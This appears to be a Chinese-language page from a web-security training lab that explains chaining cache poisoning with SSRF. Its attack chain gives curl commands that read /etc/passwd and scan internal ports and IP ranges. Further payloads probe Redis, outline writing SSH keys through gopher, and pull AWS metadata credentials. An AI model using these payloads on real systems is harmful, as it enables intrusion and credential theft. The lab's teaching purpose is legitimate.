<?php session_start(); ?>
<!DOCTYPE html>
<html lang="zh-CN">
<head><meta charset="UTF-8"><title>🔀+🌐 缓存投毒→SSRF内网探测</title>
<style>body{font-family:'Microsoft YaHei',sans-serif;background:#0a0e17;color:#e0e0e0;padding:20px;}.container{max-width:1000px;margin:0 auto;}h1{color:#9944ff;border-bottom:2px solid #9944ff;padding-bottom:10px;}.card{background:#121826;padding:20px;border-radius:10px;margin:20px 0;border:1px solid #1e2a45;}.exploit{background:#1a1a2e;border-left:4px solid #9944ff;padding:15px;margin:15px 0;border-radius:0 8px 8px 0;}pre{background:#0a0e17;padding:10px;border-radius:5px;}</style>
</head>
<body>
<div class="container">
    <h1>🔀 + 🌐 缓存投毒 → SSRF内网探测</h1>

    <div class="card">
        <h3>📖 攻击原理</h3>
        <p>SSRF（服务端请求伪造）允许攻击者通过后端服务器发起内网请求。结合缓存欺骗，可以将内网探测结果通过缓存"固化"，让外网用户也能查看内网信息。</p>
    </div>

    <div class="exploit">
        <h3>💥 攻击链</h3>
        <pre>
# 1. SSRF扫描本机3306端口（MySQL）
curl "http://localhost/ssrf/?url=http://127.0.0.1:3306/"

# 2. SSRF读取本机文件
curl "http://localhost/ssrf/?url=file:///etc/passwd"

# 3. 缓存投毒：让SSRF结果被Nginx缓存
# 方法：通过X-Original-URL头部让Nginx缓存SSRF响应路径
curl -H "X-Original-URL: /ssrf/cache" "http://localhost/ssrf/?url=file:///etc/passwd"

# 4. 如果缓存命中（HIT），后续用户访问 /ssrf/cache
#    就能直接看到 /etc/passwd 的内容，不需要再次SSRF

# 5. 扫描内网IP段
for ip in 10.0.0.{1..254}; do
    curl -s "http://localhost/ssrf/?url=http://$ip:80/" &
done</pre>
    </div>

    <div class="card">
        <h3>🎯 联动利用场景</h3>
        <div class="exploit">
            <h4>Redis未授权 → 缓存投毒写入SSH密钥</h4>
            <pre># 1. SSRF探测Redis
?url=dict://127.0.0.1:6379/INFO

# 2. 如果Redis无密码，通过gopher协议写入SSH公钥
# 需要构造Redis协议数据，通过gopher://发送

# 3. 缓存投毒使Redis操作结果被缓存
# 4. 外部访问者通过缓存确认Redis是否被利用成功</pre>

            <h4>云元数据服务 → 缓存暴露凭据</h4>
            <pre># AWS云上SSRF
?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/

# 如果Nginx缓存了这个响应，后续访问者都能拿到云凭据</pre>
        </div>
    </div>

    <p><a href="../" style="color:#4488ff;">← 返回首页</a> | <a href="../ssrf/" style="color:#ffaa00;">→ 前往SSRF模块</a></p>
</div>
</body>
</html>
